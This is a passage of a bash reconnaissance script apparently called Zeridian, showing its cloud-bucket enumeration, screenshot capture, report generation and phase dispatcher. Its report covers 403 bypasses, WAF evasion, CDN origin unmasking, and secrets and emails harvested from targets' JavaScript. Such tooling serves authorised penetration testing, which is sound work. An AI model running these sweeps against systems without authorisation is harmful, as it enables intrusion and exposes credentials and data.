    "" -assets -static -media -images -img -upload -uploads -backup -backups
    -data -prod -dev -staging -stage -test -cdn -public -files -logs -archive
    -www -web -app -db -sql -dump
  )
  local CANDS="$OUT/candidates.txt"
  {
    printf '%s\n' "$brand" "$root" "${root//./-}"
    for s in "${suffixes[@]}"; do printf '%s%s\n' "$brand" "$s"; done
  } | sed 's/^-*//; s/-$//' | tr 'A-Z' 'a-z' | grep -E '^[a-z0-9][a-z0-9-]{1,62}$' \
    | sort -u > "$CANDS"

  # Every candidate x every provider endpoint. Kept as a flat URL list so the
  # whole sweep can run through xargs instead of serially.
  local PROBES="$OUT/probes.tsv"
  : > "$PROBES"
  local c
  while read -r c; do
    [[ -z "$c" ]] && continue
    printf 'AWS\t%s\thttps://%s.s3.amazonaws.com\n'      "$c" "$c"
    printf 'AWS\t%s\thttps://%s.s3.us-east-1.amazonaws.com\n' "$c" "$c"
    printf 'AZURE\t%s\thttps://%s.blob.core.windows.net\n' "$c" "$c"
    printf 'GCS\t%s\thttps://storage.googleapis.com/%s\n'  "$c" "$c"
    printf 'GCS\t%s\thttps://%s.storage.googleapis.com\n'  "$c" "$c"
  done < "$CANDS" > "$PROBES"

  local RAW="$OUT/probe_results.tsv"
  local total; total=$(count_lines "$PROBES")
  info "Probing $total bucket endpoints ($(count_lines "$CANDS") names x 5)…"

  # 8-way parallelism: misses are NXDOMAIN (near-instant) and hits are one
  # small GET, so the sweep stays under a minute without bursting any provider.
  cut -f3 "$PROBES" | xargs -P 8 -I{} bash -c 'bucket_probe "$@"' _ {} > "$OUT/raw_codes.tsv" 2>/dev/null
  paste <(cut -f1,2 "$PROBES") "$OUT/raw_codes.tsv" > "$RAW" 2>/dev/null

  local listable
  listable=$(awk -F'\t' '$3=="LISTABLE"' "$RAW")
  if [[ -n "$listable" ]]; then
    warn "PUBLICLY LISTABLE BUCKETS: $(wc -l <<<"$listable")"
    while IFS=$'\t' read -r svc name verdict; do
      printf '%-6s %-40s %s\n' "$svc" "$name" "$verdict" >> "$FOUND"
    done <<< "$listable"
  else
    info "No publicly listable buckets found"
  fi
  # Existence without listability is still worth keeping — it shows the name is
  # taken (and would matter for takeover/typosquat questions).
  awk -F'\t' '$3=="EXISTS" { printf "%-6s %-40s EXISTS (private)\n", $1, $2 }' "$RAW" \
    >> "$OUT/existing_private.txt" 2>/dev/null
  local priv; priv=$(count_lines "$OUT/existing_private.txt")
  [[ "$priv" -gt 0 ]] && info "Registered-but-private bucket names: $priv"

  info "Findings: $(count_lines "$FOUND")"
  phase_done "cloud_buckets"
}

# ============================================================================
#  PHASE 19 — SCREENSHOT CAPTURE
# ============================================================================
# Visual recon finds what signature-based scanning never will: an unlisted
# admin panel, a staging banner, a debug page, a login form on an old host.
#
# One screenshot per distinct ORIGIN, not per URL. 400 paths on the same host
# are the same picture — taking them all burns the time budget on page 1 of a
# single site while half the estate never gets looked at.

# screenshot_failure_reason <logfile> <captured_count>
# Echo a human-readable reason ONLY when nothing was captured AND the log
# proves the browser side failed. Zero captures from a clean log means
# "nothing to capture" — a genuine result — while zero captures with
# `code=0` on every probe means chromium never received ANY response, which
# must never be reported as a clean 0 (that is how the reviewed run marked
# the phase complete and made --resume skip it forever).
# Missing/unreadable log => echo nothing: failure cannot be proven from
# evidence we do not have.
screenshot_failure_reason() {
  local logfile="$1" n="${2:-}"
  # Strict integer guard: a padded/absent count is not "zero captures".
  [[ "$n" =~ ^[0-9]+$ ]] || return 0
  (( n > 0 )) && return 0
  [[ -r "$logfile" ]] || return 0
  if grep -qiE 'code=0|http response code was filtered' "$logfile" 2>/dev/null; then
    echo "browser never received a response (gowitness reported http response code was filtered, code=0) — 0 captures is a browser failure, not an empty target"
  elif grep -qiE 'no writers have been configured' "$logfile" 2>/dev/null; then
    echo "gowitness configured no output writers — screenshots could not be written"
  elif grep -qiE 'failed to launch|exec: "chromium|browser failed' "$logfile" 2>/dev/null; then
    echo "chromium/browser launch failed — no page was ever loaded"
  fi
  return 0
}

phase_screenshots() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 19: SCREENSHOT CAPTURE ══════════${NC}"
  local SHOTDIR="$OUTDIR/screenshots"
  mkdir -p "$SHOTDIR"

  local LIVE="$OUTDIR/live/urls.txt"
  if [[ ! -s "$LIVE" ]]; then
    info "No live URLs to screenshot"
    phase_done "screenshots"; return 0
  fi
  if [[ -z "${TOOLS[gowitness]:-}" ]]; then
    warn "gowitness not installed — screenshots skipped"
    phase_done "screenshots"; return 0
  fi

  local TARGETS="$OUTDIR/scan/screenshot_targets.txt"
  # Dedupe on scheme://host[:port]: that is the origin, the thing that
  # actually determines whether the page looks different.
  awk 'match($0, /^[a-zA-Z][a-zA-Z0-9+.-]*:\/\/[^\/?#]+/) {
         o = substr($0, RSTART, RLENGTH)
         if (!(o in seen)) { seen[o] = 1; print o }
       }' "$LIVE" | head -200 > "$TARGETS"
  info "Origins to screenshot: $(count_lines "$TARGETS")"

  # gowitness v3 renamed `file` -> `scan file` and moved the output dir to
  # --screenshot-path. Probe for the v3 shape rather than hardcoding a version.
  local chrome=()
  local chromepath
  chromepath=$(command -v chromium 2>/dev/null || command -v chromium-browser 2>/dev/null || true)
  [[ -n "$chromepath" ]] && chrome=(--chrome-path "$chromepath")

  # Snapshot gowitness's own stderr for the total-failure check below: run_cmd
  # normally consumes it into recon.log, where phase_screenshots would never
  # see it — and a browser that answered NOTHING looks identical to a clean
  # zero without it. Set around BOTH version branches (the --help probe does
  # not go through run_cmd, so it cannot touch the snapshot), cleared
  # immediately after so no later run_cmd in this run inherits it.
  RUN_ERR_COPY="$OUTDIR/scan/gowitness.log"
  if timeout 20 "${TOOLS[gowitness]}" scan --help >/dev/null 2>&1; then
    run_cmd "gowitness (screenshots)" timeout 900 "${TOOLS[gowitness]}" scan file \
      -f "$TARGETS" -s "$SHOTDIR" -t 4 -T 25 \
      --screenshot-format png --http-code-filter 200 301 302 401 403 405 500 \
      "${chrome[@]}" < /dev/null
  else
    run_cmd "gowitness (screenshots)" timeout 900 "${TOOLS[gowitness]}" file \
      -f "$TARGETS" -P "$SHOTDIR" -t 4 -T 25 "${chrome[@]}" < /dev/null
  fi
  RUN_ERR_COPY=""

  local n; n=$(find "$SHOTDIR" -type f \( -name '*.png' -o -name '*.jpg' -o -name '*.jpeg' \) 2>/dev/null | wc -l)
  n=$((n + 0))   # wc pads its count; the status file and the failure helper
                 # both do strict integer comparisons on it
  # Manifest: phase_stat() counts LINES, so the report needs a list file rather
  # than a directory listing.
  find "$SHOTDIR" -type f \( -name '*.png' -o -name '*.jpg' -o -name '*.jpeg' \) 2>/dev/null \
    | sort > "$OUTDIR/scan/screenshot_list.txt"
  info "Screenshots written: $n -> $SHOTDIR"
  [[ "$n" -gt 0 ]] && warn "Review these visually — $n origin(s) captured"

  # Three states instead of a bare count, because "0 captured" hides which of
  # two very different things happened (see screenshot_failure_reason):
  #   CAPTURED  n > 0
  #   EMPTY     n == 0, log shows no browser failure — nothing to capture
  #   FAILED    n == 0, log proves the browser never responded
  local statusf="$OUTDIR/scan/screenshot_status.txt"
  local reason=""
  if [[ "$n" -gt 0 ]]; then
    printf 'CAPTURED\t%s\n' "$n" > "$statusf"
    phase_done "screenshots"
    return 0
  fi
  reason=$(screenshot_failure_reason "$OUTDIR/scan/gowitness.log" "$n")
  if [[ -n "$reason" ]]; then
    printf 'FAILED\t%s\n' "$reason" > "$statusf"
    # phase_skip, NOT phase_done: a marker of "ran" would freeze this failure
    # for every future --resume, and the report would keep rendering a clean 0
    # for a browser that never answered.
    warn "$reason"
    phase_skip "screenshots" "$reason"
    return 0
  fi
  printf 'EMPTY\t%s\n' "zero captures, no browser failure evidence — nothing to capture" > "$statusf"
  phase_done "screenshots"
}

# ============================================================================
#  REPORT GENERATION
# ============================================================================
generate_report() {
  echo -e "\n${BOLD}${MAGENTA}═══════════════════════════════════════════════════════════${NC}"
  echo -e "${BOLD}${MAGENTA}                  ZERIDIAN REPORT SUMMARY                    ${NC}"
  echo -e "${BOLD}${MAGENTA}═══════════════════════════════════════════════════════════${NC}"
  echo ""

  local REPORT="$OUTDIR/REPORT.md"

  # Execution context. The Nov-4 run was launched as root, which left an
  # entire output tree owned by root inside a normal user's home directory —
  # files that account could not then move or delete. Nothing in this tool
  # requires root: nmap carries cap_net_raw and picks SYN itself, and the
  # scanners fall back to connect mode when unprivileged. Say which happened.
  local ctx
  if [[ "${EUID:-0}" -eq 0 ]]; then
    ctx="⚠️ **root** (euid 0) — every file in this run is root-owned"
  else
    ctx="\`$(id -un 2>/dev/null || echo '?')\` (euid ${EUID:-?})"
  fi

  cat > "$REPORT" << EOF
# Zeridian Recon Report — $TARGET
**Date:** $(date '+%Y-%m-%d %H:%M:%S')
**Mode:** $MODE
**Run by:** $ctx$( [[ "${EUID:-0}" -eq 0 ]] && echo " — no phase here needs root; rerun as a normal user" )

> **How to read the Count column:** \`skipped\` means the phase did **not**
> execute in this mode (or its tool was unavailable) — it is *not* a result.
> A number means the phase genuinely ran and found that many items. Never
> read \`skipped\` as "clean". The reasons for every skipped phase are listed
> at the end of this report.
>
> A non-zero **Network connection errors** count below means part of the
> target could not be *reached*. Those zeros mean "never got an answer",
> not "found nothing" — see the matching section at the end.

## Summary
| Metric | Count | Phase |
|--------|-------|-------|
| Subdomains found | $(phase_stat subdomains "$OUTDIR/subdomains/subdomains.txt") | 1 |
| Resolved hosts | $(phase_stat subdomains "$OUTDIR/subdomains/resolved.txt") | 1 |
| Live HTTP services | $(phase_stat probe "$OUTDIR/live/urls.txt") | 2 |
| Takeover candidates | $(phase_stat takeover "$OUTDIR/vulns/takeover_candidates.txt") | 3 |
| — of which DANGLING | $(phase_stat takeover "$OUTDIR/vulns/dangling_cnames.txt") | 3 |
| Unique URLs | $(phase_stat urls "$OUTDIR/urls/all_urls.txt") | 4 |
| Parameters | $(phase_stat urls "$OUTDIR/urls/parameters.txt") | 4 |
| JS files | $(phase_stat urls "$OUTDIR/urls/js_files.txt") | 4 |
| Sensitive files | $(phase_stat secrets "$OUTDIR/vulns/sensitive_files.txt") | 5 |
| Directories found | $(phase_stat dirs "$OUTDIR/dirs/all_dirs.txt") | 6 |
| — rejected by baseline filter | $(phase_stat dirs "$OUTDIR/dirs/rejected_dirs.txt") | 6 |
| — hosts with no 404 baseline | $(phase_stat dirs "$OUTDIR/dirs/no_404_hosts.txt") | 6 |
| Open ports (confirmed) | $(phase_stat ports "$OUTDIR/ports/open_ports.txt") | 7 |
| — candidates not confirmed | $(phase_stat ports "$OUTDIR/ports/unverified_ports.txt") | 7 |
| — shared-IPs excluded from scan | $(phase_stat ports "$OUTDIR/ports/ips_shared.txt") | 7 |
| Vulnerabilities | $(phase_stat nuclei "$OUTDIR/vulns/nuclei_findings.txt") | 11 |
| Secrets in JS | $(phase_stat js_secrets "$OUTDIR/vulns/js_secrets.txt") | 12 |
| LFI candidates | $(phase_stat params "$OUTDIR/vulns/lfi_candidates.txt") | 13 |
| Blocked (401/403) URLs | $(phase_stat bypass403 "$OUTDIR/vulns/blocked_urls.txt") | 15 |
| Access-control bypasses (VERIFIED) | $(phase_stat bypass403 "$OUTDIR/vulns/bypass_403.txt") | 15 |
| — 2xx that failed body checks | $(phase_stat bypass403 "$OUTDIR/vulns/bypass_403.rejected.txt") | 15 |
| — nomore403, not replayed | $(phase_stat bypass403 "$OUTDIR/vulns/bypass_403.unverified.txt") | 15 |
| Origin IP findings | $(phase_stat origin_ip "$OUTDIR/vulns/origin_matches.txt") | 16 |
| Open redirect findings | $(phase_stat open_redirect "$OUTDIR/vulns/open_redirect.json") | 17 |
| Listable cloud buckets | $(phase_stat cloud_buckets "$OUTDIR/vulns/cloud_buckets.txt") | 18 |
| Private buckets (taken) | $(phase_stat cloud_buckets "$OUTDIR/scan/buckets/existing_private.txt") | 18 |
| Screenshots captured | $(phase_stat screenshots "$OUTDIR/scan/screenshot_list.txt") | 19 |
| Emails harvested | $(phase_stat js_secrets "$OUTDIR/creds/emails.txt") | 12 |
| Unique secret values | $(phase_stat js_secrets "$OUTDIR/creds/keys.txt") | 12 |
| WAF present | $(waf_verdict_label) | 9 |
| WAF evasion verdicts | $(phase_stat waf "$OUTDIR/scan/waf_bypass.txt") | 9 |
| Network connection errors | $( [[ -s "${NETERR_LOG:-/nonexistent}" ]] && awk 'END{print NR}' "${NETERR_LOG:-/nonexistent}" || echo 0 ) | — |
EOF

  if [[ -s "$OUTDIR/vulns/nuclei_findings.txt" ]]; then
    echo -e "\n## Vulnerabilities\n\`\`\`" >> "$REPORT"
    cat "$OUTDIR/vulns/nuclei_findings.txt" >> "$REPORT"
    echo -e "\n\`\`\`" >> "$REPORT"
  fi

  if [[ -s "$OUTDIR/vulns/sensitive_files.txt" ]]; then
    echo -e "\n## Sensitive Files\n\`\`\`" >> "$REPORT"
    cat "$OUTDIR/vulns/sensitive_files.txt" >> "$REPORT"
    echo -e "\n\`\`\`" >> "$REPORT"
  fi

  if [[ -s "$OUTDIR/vulns/js_secrets.txt" ]]; then
    echo -e "\n## JS Secrets\n\`\`\`" >> "$REPORT"
    head -50 "$OUTDIR/vulns/js_secrets.txt" >> "$REPORT"
    echo -e "\n\`\`\`" >> "$REPORT"
  fi

  if [[ -s "$OUTDIR/live/tech_summary.txt" ]]; then
    echo -e "\n## Technology Stack\n\`\`\`" >> "$REPORT"
    cat "$OUTDIR/live/tech_summary.txt" >> "$REPORT"
    echo -e "\n\`\`\`" >> "$REPORT"
  fi

  if [[ -s "$OUTDIR/vulns/bypass_403.txt" ]]; then
    echo -e "\n## Access-Control Bypasses (VERIFIED)\n" >> "$REPORT"
    echo -e "Each entry was **replayed with its response body** and judged against two" >> "$REPORT"
    echo -e "controls from the same host: the refusal body for that exact path, and the" >> "$REPORT"
    echo -e "site's own front page. A \`VERIFIED\` row returned a 2xx whose bytes match" >> "$REPORT"
    echo -e "neither control, on a path that did not move underneath the request." >> "$REPORT"
    echo -e "" >> "$REPORT"
    echo -e "A status change on its own is **not** counted. \`vulns/bypass_403.rejected.txt\`" >> "$REPORT"
    echo -e "holds every 2xx that failed a body check, each with its reason:" >> "$REPORT"
    echo -e "\`REJECT-EMPTY\` (e.g. \`OPTIONS → 204\`, zero bytes) · \`REJECT-DENIAL-BODY\`" >> "$REPORT"
    echo -e "(same bytes as the refusal) · \`REJECT-HOMEPAGE\` (the site's own index —" >> "$REPORT"
    echo -e "typically \`/admin/..\` normalising to \`/\`) · \`REJECT-NORMALIZED\` /" >> "$REPORT"
    echo -e "\`REJECT-REDIRECTED\` (the path moved, e.g. to \`/login\`)." >> "$REPORT"
    echo -e "" >> "$REPORT"
    if [[ -s "$OUTDIR/vulns/bypass_403.unverified.txt" ]]; then
      echo -e "\`vulns/bypass_403.unverified.txt\` holds nomore403's findings: its payload" >> "$REPORT"
      echo -e "column is a human description that cannot be re-issued faithfully, so those" >> "$REPORT"
      echo -e "rows are kept for a human rather than promoted to VERIFIED." >> "$REPORT"
    fi
    echo -e "\n\`\`\`" >> "$REPORT"
    head -60 "$OUTDIR/vulns/bypass_403.txt" >> "$REPORT"
    echo -e "\n\`\`\`" >> "$REPORT"
  fi

  # Origin posture + categorised candidates. The posture is rendered even
  # when there are no findings at all: "not behind a proxy" IS a result, and
  # hiding it behind an empty table would make the good case invisible while
  # leaving the reader to wonder whether the phase ever ran.
  local rep_posture="$OUTDIR/scan/origin_posture.txt"
  if [[ -s "$rep_posture" || -s "$OUTDIR/vulns/origin_matches.txt" ]]; then
    {
      echo ""
      echo "## Origin / Direct-IP Findings"
      echo ""
      if [[ -s "$rep_posture" ]]; then
        local rp_state rp_target rp_why
        IFS=$'\t' read -r rp_state rp_target rp_why < "$rep_posture" || true
        case "$rp_state" in
          DIRECT)
            echo "> **Posture: \`DIRECT\`** — $rp_target is **not** behind Cloudflare or"
            echo "> any other third-party platform. That is the good case: there is no edge"
            echo "> to bypass and DNS already holds the real servers, so the addresses below"
            echo "> are the servers themselves rather than an unmasking result."
            ;;
          PROXIED)
            echo "> **Posture: \`PROXIED\`** — edge evidence: $rp_why. The rows below are"
            echo "> candidates for the origin *behind* that edge."
            ;;
          *)
            echo "> **Posture: \`UNKNOWN\`** — $rp_why. Nothing is claimed about a proxy"
            echo "> either way: the probe never received an answer."
            ;;
        esac
        echo ""
      fi
      echo "\`ORIGIN\`       = matched the target body and answered with **no** CDN headers."
      echo "\`EDGE\`         = matched but still serves CDN headers — **not** a bypass."
      echo "\`INCONCLUSIVE\` = the IP answered nothing, so nothing is claimed about it."
      echo "\`DIRECT\`       = target not proxied — this address is the real server."
      echo ""
      echo "| Candidate bucket | Count | File |"
      echo "|------------------|-------|------|"
      echo "| Confirmed origin | $(count_lines "$OUTDIR/vulns/origin_confirmed.txt") | \`vulns/origin_confirmed.txt\` |"
      echo "| Edge (not a bypass) | $(count_lines "$OUTDIR/vulns/origin_edge.txt") | \`vulns/origin_edge.txt\` |"
      echo "| Inconclusive (no answer) | $(count_lines "$OUTDIR/vulns/origin_inconclusive.txt") | \`vulns/origin_inconclusive.txt\` |"
      echo "| Direct (target not proxied) | $(count_lines "$OUTDIR/vulns/origin_direct.txt") | \`vulns/origin_direct.txt\` |"
      if [[ -s "$OUTDIR/vulns/origin_matches.txt" ]]; then
        echo ""
        echo '```'
        head -40 "$OUTDIR/vulns/origin_matches.txt"
        echo '```'
      fi
    } >> "$REPORT"
  fi

  if [[ -s "$OUTDIR/vulns/cloud_buckets.txt" ]]; then
    echo -e "\n## Publicly Listable Cloud Buckets\n" >> "$REPORT"
    echo -e "A \`LISTABLE\` verdict means an unauthenticated GET returned the provider's\nlisting document — anyone can read the bucket's contents. This is the\nreportable finding; \`EXISTS (private)\` is kept only as a name-taken note.\n\`\`\`" >> "$REPORT"
    cat "$OUTDIR/vulns/cloud_buckets.txt" >> "$REPORT"
    echo -e "\n\`\`\`" >> "$REPORT"
  fi

  if [[ -s "$OUTDIR/creds/emails.txt" || -s "$OUTDIR/creds/keys.txt" ]]; then
    echo -e "\n## Credentials & Contacts (creds/)\n" >> "$REPORT"
    if [[ -s "$OUTDIR/creds/keys.txt" ]]; then
      echo -e "\n**Unique secret values** (deduplicated across bundles):\n\`\`\`" >> "$REPORT"
      head -30 "$OUTDIR/creds/keys.txt" >> "$REPORT"
      echo -e "\n\`\`\`" >> "$REPORT"
    fi
    if [[ -s "$OUTDIR/creds/emails.txt" ]]; then
      echo -e "\n**Email addresses:**\n\`\`\`" >> "$REPORT"
      head -30 "$OUTDIR/creds/emails.txt" >> "$REPORT"
      echo -e "\n\`\`\`" >> "$REPORT"
    fi
  fi

  if [[ -s "$OUTDIR/scan/screenshot_list.txt" ]]; then
    echo -e "\n## Screenshots\n" >> "$REPORT"
    echo -e "One capture per distinct origin (\`scheme://host[:port]\`), so a site with 400\npaths is one image rather than 400. Files are under \`screenshots/\`.\n\`\`\`" >> "$REPORT"
    head -30 "$OUTDIR/scan/screenshot_list.txt" >> "$REPORT"
    echo -e "\n\`\`\`" >> "$REPORT"
  fi

  echo ""
  # --- Skipped-phase appendix ---------------------------------------------
  # A bare "0" is indistinguishable from "ran and found nothing". Every phase
  # that was invoked but could not produce a result recorded WHY in its
  # marker, so a gap in the findings is attributable to a missing tool or an
  # unmet prerequisite rather than to a clean target.
  local skipped_rows="" mfile pname reason
  if [[ -n "${RAN_DIR:-}" && -d "$RAN_DIR" ]]; then
    for mfile in "$RAN_DIR"/ran_*; do
      [[ -f "$mfile" ]] || continue
      pname="${mfile##*/ran_}"
      reason=$(phase_skip_reason "$pname")
      [[ -z "$reason" ]] && continue
      skipped_rows+="| \`$pname\` | $reason |"$'\n'
    done
  fi
  if [[ -n "$skipped_rows" ]]; then
    {
      echo ""
      echo "## Skipped phases (and why)"
      echo ""
      echo "These phases were **invoked but produced no result**, so their Count reads"
      echo "\`skipped\`. This is why — which is what makes a gap in the findings"
      echo "attributable to a missing tool or an unmet prerequisite instead of a clean"
      echo "target. Install the prerequisite and re-run with \`--resume\` to retry them."
      echo ""
      echo "| Phase | Reason |"
      echo "|-------|--------|"
      printf '%s' "$skipped_rows"
    } >> "$REPORT"
  fi

  # --- Network connection errors --------------------------------------------
  # Separate from the skipped table above on purpose: those phases never ran
  # to a conclusion, these RAN and could not get an answer. Both produce
  # zeros, and a zero from an unreachable host is the one that reads as
  # "clean" purely by accident — which is why the count is also surfaced at
  # the top of the Summary.
  if [[ -s "${NETERR_LOG:-/nonexistent}" ]]; then
    {
      echo ""
      echo "## Network connection errors"
      echo ""
      echo "These tools **could not reach the target**. Their output is incomplete: a"
      echo "zero above that belongs to one of them means *no answer was received*, not"
      echo "*nothing is there*. Verify connectivity, then re-run with \`--resume\` to"
      echo "close these gaps."
      echo ""
      echo "| Phase | Tool | What the tool reported |"
      echo "|-------|------|------------------------|"
      local np nt nh
      while IFS=$'\t' read -r np nt nh; do
        [[ -n "$np" ]] || continue
        # A `|` inside the tool's own error text would split the table row.
        nh=${nh//|//}
        echo "| \`$np\` | $nt | \`$nh\` |"
      done < "${NETERR_LOG}"
    } >> "$REPORT"
  fi

  # Phases the MODE never invoked have no marker at all, so they also read
  # `skipped` in the table but would otherwise be invisible in this appendix.
  # Name them explicitly: "not run because quick mode excludes it" is a
  # different statement from "tool missing", and both differ from a clean 0.
  local not_run=() k
  for k in "${ALL_PHASE_KEYS[@]}"; do
    [[ -n "$k" ]] || continue
    [[ -f "$RAN_DIR/ran_$k" ]] && continue
    not_run+=("$k")
  done
  if [[ ${#not_run[@]} -gt 0 ]]; then
    {
      echo ""
      echo "## Phases not run in \`$MODE\` mode"
      echo ""
      echo "These were excluded by the mode, not attempted and not failed. Their rows"
      echo "above read \`skipped\` for this reason:"
      echo ""
      echo "| Phase | Why |"
      echo "|-------|-----|"
      local p
      for p in "${not_run[@]}"; do
        echo "| \`$p\` | not in \`$MODE\` mode — run with \`-m full\` to include it |"
      done
    } >> "$REPORT"
  fi

  info "Report saved: $REPORT"
  info "Full output : $OUTDIR/"
  echo ""
  log "Directory structure:"
  find "$OUTDIR" -type f | head -40 | while read -r f; do echo "  $f"; done
  echo ""
  echo -e "${BOLD}${GREEN}Zeridian run complete for $TARGET${NC}"
}

# ============================================================================
#  MAIN — EXECUTE PHASES
# ============================================================================
# The dispatcher is the single source of truth for which phase runs in which
# mode. `active` and `full` are identical today; `full` is kept as the default
# alias so they can diverge later without breaking existing invocations.
#
# scope_init/clear_markers are called HERE, not up with the argument parsing:
# bash only resolves a function at call time, so they must not execute before
# their definitions further down the file have been read.
START=$(date +%s)

# Running as root costs something and buys nothing here: every file this run
# writes becomes root-owned inside a normal user's home directory, and that is
# exactly what the Nov-4 run left behind — an entire output tree the account
# could not move or delete without sudo. No phase requires raw sockets: nmap
# carries cap_net_raw and selects SYN itself, and the port scanners fall back
# to connect mode when unprivileged.
if [[ "${EUID:-0}" -eq 0 ]]; then
  echo -e "${BOLD}${YELLOW}[!] Running as ROOT — not required, and every output file will be root-owned.${NC}"
  echo -e "${YELLOW}    Nothing in this tool needs root. Re-run as your normal user for clean ownership.${NC}"
fi

scope_init
[[ "$FRESH" == "1" ]] && clear_markers

case "$MODE" in
  passive)
    run_phase phase_subdomains
    run_phase phase_urls
    run_phase phase_fingerprint
    ;;
  quick)
    run_phase phase_subdomains
    run_phase phase_probe
    run_phase phase_takeover
    run_phase phase_fingerprint
    run_phase phase_ssl
    run_phase phase_waf
    ;;
  active|full)
    run_phase phase_subdomains
    run_phase phase_probe
    run_phase phase_takeover
    run_phase phase_urls
    run_phase phase_secrets
    run_phase phase_dirs
    run_phase phase_ports
    run_phase phase_ssl
    run_phase phase_waf
    run_phase phase_fingerprint
    run_phase phase_nuclei
    run_phase phase_js_secrets
    run_phase phase_js_endpoints
    run_phase phase_params
    run_phase phase_bypass403
    run_phase phase_origin_ip
    run_phase phase_open_redirect
    run_phase phase_cloud_buckets
    run_phase phase_screenshots
    ;;
  *)
    err "Unknown mode: $MODE (use: quick|full|passive|active)"
    exit 1
    ;;
esac

END=$(date +%s)
echo ""
info "Total time: $(( (END - START) / 60 ))m $(( (END - START) % 60 ))s"
generate_report
